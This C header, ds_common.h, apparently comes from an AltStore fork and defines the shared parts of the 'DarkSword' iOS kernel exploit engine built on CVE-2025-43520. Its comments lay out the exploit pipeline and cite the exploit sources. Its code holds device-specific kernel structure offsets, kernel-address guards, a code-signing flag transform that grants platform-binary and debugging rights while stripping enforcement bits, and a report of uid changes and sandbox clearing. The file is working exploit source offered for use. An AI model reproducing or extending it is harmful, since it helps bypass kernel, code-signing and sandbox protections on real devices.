//
//  ds_common.h
//  AltStore (fork) — DarkSword engine, shared definitions.
//
//  The rewrite replaces the old KernelExploit + ForkKit/KernelExploit machinery
//  (vendored "ClearSword" trigger + 50 rounds of offset-discovery scaffolding) with a
//  compact, deterministic pipeline:
//
//      ds_run() = trigger (DarkSword/CVE-2025-43520 race) -> kernel r/w
//               -> verified struct chain (every hop checked against a kernel-enforced
//                  invariant before use)
//               -> post-exploit (csflags / uid / sandbox label slot) written ONLY through
//                  PROVEN physical-aperture aliases of the read-only zones.
//
//  SOURCES (all consulted, do not "fix" these numbers from memory):
//   * Trigger mechanics: github.com/opa334/darksword-kexploit (src/main.m) and
//     github.com/htimesnine/DarkSword-RCE (the original leaked chain); the same bug was
//     vendored in this fork as ClearSword (TheRealClarity/ClearSword, CVE-2025-43520,
//     race in cluster_write_contig / cluster_read_contig).
//   * Read-only zone mechanics: xnu-8796.141.3 zalloc.c:7002 (zalloc_ro_mut ->
//     pmap_ro_zone_memcpy), pmap.c:11819 (memcpy(phystokv(pa), ...)) — the aperture
//     alias is the SAME storage XNU itself writes.
//   * CS flags: xnu-8796.141.3 osfmk/kern/cs_blobs.h (verified verbatim).
//   * ucred layout: xnu-8796.141.3 bsd/sys/ucred.h (cr_uid 0x18 / cr_ruid 0x1c /
//     cr_svuid 0x20 — cr_rw, cr_unused, cr_ref precede posix_cred).
//   * Device-verified values from this fork's own logs (docs/BAO_CAO_DOT_45..50,
//     iPhone10,5 / iOS 16.7.16 / 20H392): cr_label 0x78, l_perpolicy 0x08,
//     p_proc_ro 0x18, pr_csflags 0x1c, pr_ucred 0x20, thread_t_ro 0x350 (A11).
//
//  SAFETY CONTRACT — FAIL CLOSED:
//   * A kernel address is only dereferenced after plausibility checks.
//   * A struct offset is only used after a kernel-enforced invariant verified it
//     (back-reference, known-value, or cross-check). See ds_chain.c / ds_post.c.
//   * Nothing is written except through a proven aperture alias (read the same word
//     through both addresses, require equality, require non-zero) — a plain write to
//     a read-only zone PANICS the kernel (fork round 37, panic-full-2026-12-02).
//   * Every loop is bounded. A lost race or wrong candidate costs a refusal, never a
//     hang and never a reboot.
//

#ifndef DS_COMMON_H
#define DS_COMMON_H

#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdarg.h>
#include <stdio.h>

// The Apple-specific surface is skipped for the Linux pure-logic tests
// (Tests/DarkSwordC): ds_physmap.c + the inline math here are deliberately free of
// Mach/IOSurface so the address-translation safety contract can be pinned in CI.
#ifndef DS_PURE_TEST_BUILD
#include <stdatomic.h>
#include <pthread.h>
#include <mach/mach.h>
#include <sys/uio.h>
#include <sys/syslimits.h>
#endif

// MARK: Logging

void ds_log_emit(const char *level, const char *format, ...);
void ds_log_set_callback(void (*callback)(const char *line));

/// Non-variadic entry point for Swift: Swift cannot call imported C variadics
/// ("Variadic function is unavailable" on iOS), so the Swift side formats first
/// and calls this. Implemented in ds_api.c as ds_log_emit(level, "%s", message).
void ds_log_swift(const char *level, const char *message);

#define DS_LOG(fmt, ...)        ds_log_emit("i", fmt, ##__VA_ARGS__)
#define DS_LOG_ERR(fmt, ...)    ds_log_emit("err", fmt, ##__VA_ARGS__)
#define DS_LOG_DEBUG(fmt, ...)  ds_log_emit("debug", fmt, ##__VA_ARGS__)

// MARK: Kernel address guards

/// Object-pointer guard used on the WRITE path. Kernel object pointers on the
/// A11-family layout have bits 63:40 set to 0xFFFFFF. On ARM_LARGE_MEMORY devices the
/// aperture lives at 0xfffffe… — the aperture/probe math uses ds_kernel_va() instead
/// (see ds_physmap.h), which accepts the wider range. Keep the tight range here: on a
/// non-large-memory device nothing legitimately maps at 0xfffffe0000000000, and a
/// refused write is recoverable while a refused-free fault is a panic.
static inline bool ds_kaddr_plausible(uint64_t address) {
    if (address == 0) { return false; }
    return (address >> 40) == 0xFFFFFFULL;
}

/// Same, plus 8-byte alignment (for read-modify-write of whole words).
static inline bool ds_kaddr_plausible_aligned(uint64_t address) {
    return (address % 8 == 0) && ds_kaddr_plausible(address);
}

/// The primitive memcpy()s 32 bytes, so 4-byte alignment is the real requirement
/// (fork round 36: demanding 8 broke the load-bearing socket refcount bump).
static inline bool ds_kaddr_plausible_word(uint64_t address) {
    return (address % 4 == 0) && ds_kaddr_plausible(address);
}

/// Any kernel VA (arm64, both 16K layouts): 0xfffffe0000000000 or above.
/// pmap.h:227/229 — LOW_GLOBAL_BASE_ADDRESS for both layouts.
#define DS_KERNEL_VA_MIN 0xfffffe0000000000ULL
static inline bool ds_kernel_va(uint64_t va) {
    return va >= DS_KERNEL_VA_MIN;
}

// MARK: CS flags (verbatim from xnu-8796.141.3 osfmk/kern/cs_blobs.h)

#define DS_CS_VALID                 0x00000001
#define DS_CS_ADHOC                 0x00000002
#define DS_CS_GET_TASK_ALLOW        0x00000004
#define DS_CS_INSTALLER             0x00000008
#define DS_CS_FORCED_LV             0x00000010
#define DS_CS_HARD                  0x00000100
#define DS_CS_KILL                  0x00000200
#define DS_CS_RESTRICT              0x00000800
#define DS_CS_ENFORCEMENT           0x00001000
#define DS_CS_REQUIRE_LV            0x00002000
#define DS_CS_ENTITLEMENTS_VALIDATED 0x00004000
#define DS_CS_KILLED                0x01000000
#define DS_CS_PLATFORM_BINARY       0x04000000
#define DS_CS_DEBUGGED              0x10000000
#define DS_CS_SIGNED                0x20000000
#define DS_CS_DEV_CODE              0x40000000

/// Pure transform: gain platform/debugged/get-task-allow/installer/valid; drop the
/// kill/hard/restrict/enforcement/library-validation/killed bits. Idempotent.
/// (Kept identical to the behaviour the previous rounds tested on-device.)
static inline uint32_t ds_csflags_after(uint32_t before) {
    uint32_t after = before
        | DS_CS_PLATFORM_BINARY | DS_CS_DEBUGGED | DS_CS_GET_TASK_ALLOW
        | DS_CS_INSTALLER | DS_CS_VALID;
    after &= ~(DS_CS_HARD | DS_CS_KILL | DS_CS_RESTRICT | DS_CS_ENFORCEMENT
               | DS_CS_REQUIRE_LV | DS_CS_FORCED_LV | DS_CS_KILLED);
    return after;
}

// MARK: 32-bit field access inside a 64-bit kernel word

static inline uint32_t ds_word_read32(uint64_t word, uint64_t addr) {
    unsigned shift = (unsigned)(addr & 7ULL) * 8u;
    return (uint32_t)(word >> shift);
}

static inline uint64_t ds_word_replace32(uint64_t word, uint64_t addr, uint32_t val) {
    unsigned shift = (unsigned)(addr & 7ULL) * 8u;
    uint64_t mask = 0xFFFFFFFFULL << shift;
    return (word & ~mask) | (((uint64_t)val) << shift);
}

// MARK: Mach VM declarations (not in the public SDK)

#ifndef DS_PURE_TEST_BUILD
kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address,
                          mach_vm_size_t size, mach_vm_offset_t mask, int flags,
                          mem_entry_name_port_t object, memory_object_offset_t offset,
                          boolean_t copy, vm_prot_t cur_protection,
                          vm_prot_t max_protection, vm_inherit_t inheritance);
kern_return_t mach_vm_allocate(vm_map_t target, mach_vm_address_t *address, mach_vm_size_t size, int flags);
kern_return_t mach_vm_deallocate(vm_map_t target, mach_vm_address_t address, mach_vm_size_t size);
#endif

// MARK: Run report (the one C->Swift surface)

#define DS_RC_OK              0
#define DS_RC_SIMULATOR    (-100)  // engine not built for this platform
#define DS_RC_BUSY         (-101)  // a run is already in progress
#define DS_RC_UNSUPPORTED  (-102)  // iOS version outside the supported range
#define DS_RC_TRIGGER      (-103)  // the exploit race failed (no kernel r/w)
#define DS_RC_KRW_DEAD     (-104)  // engine returned 0 but the primitive does not answer
#define DS_RC_CHAIN        (-105)  // struct chain (proc/task/pmap) could not be verified
#define DS_RC_PHYSMAP      (-106)  // aperture translation could not be proven
#define DS_RC_POST_PARTIAL (-107)  // chain verified; some writes were refused (see fields)
#define DS_RC_SANDBOX      (-108)  // sandbox slot could not be identified/verified

typedef struct ds_run_report {
    int      rc;

    // environment
    char     osversion[64];
    char     machine[64];
    double   elapsed_ms;

    // trigger stage
    uint64_t kernel_base;
    uint64_t kernel_slide;

    // verified chain
    uint64_t self_proc;
    uint64_t self_proc_ro;
    uint64_t self_task;
    uint64_t self_pmap;
    uint64_t kernel_pmap;       // translation root (kernel task's pmap)
    char     chain_branch[32];  // which offset branch/geometry verified, e.g. "17.4+/subPageL1"

    // post-exploit outcome (0 = untouched)
    uint32_t csflags_before;
    uint32_t csflags_after;
    uint32_t uid_after;
    bool     sandbox_cleared;
    int      sandbox_slot;      // verified Sandbox policy slot, -1 when unknown
} ds_run_report;

/// Full pipeline. Blocking (socket spray + race): call off the main thread.
/// Reports everything it learned even on failure. `rc == DS_RC_OK` means kernel r/w is
/// live AND the post-exploit patches were applied AND the sandbox was cleared.
int ds_run(ds_run_report *out);

/// True when the kernel r/w primitive answers (kernel Mach-O magic through the primitive).
bool ds_krw_live(void);

/// This process's current cs flags via csops(CS_OPS_STATUS). 0 on failure.
uint32_t ds_self_csflags(void);

#endif /* DS_COMMON_H */
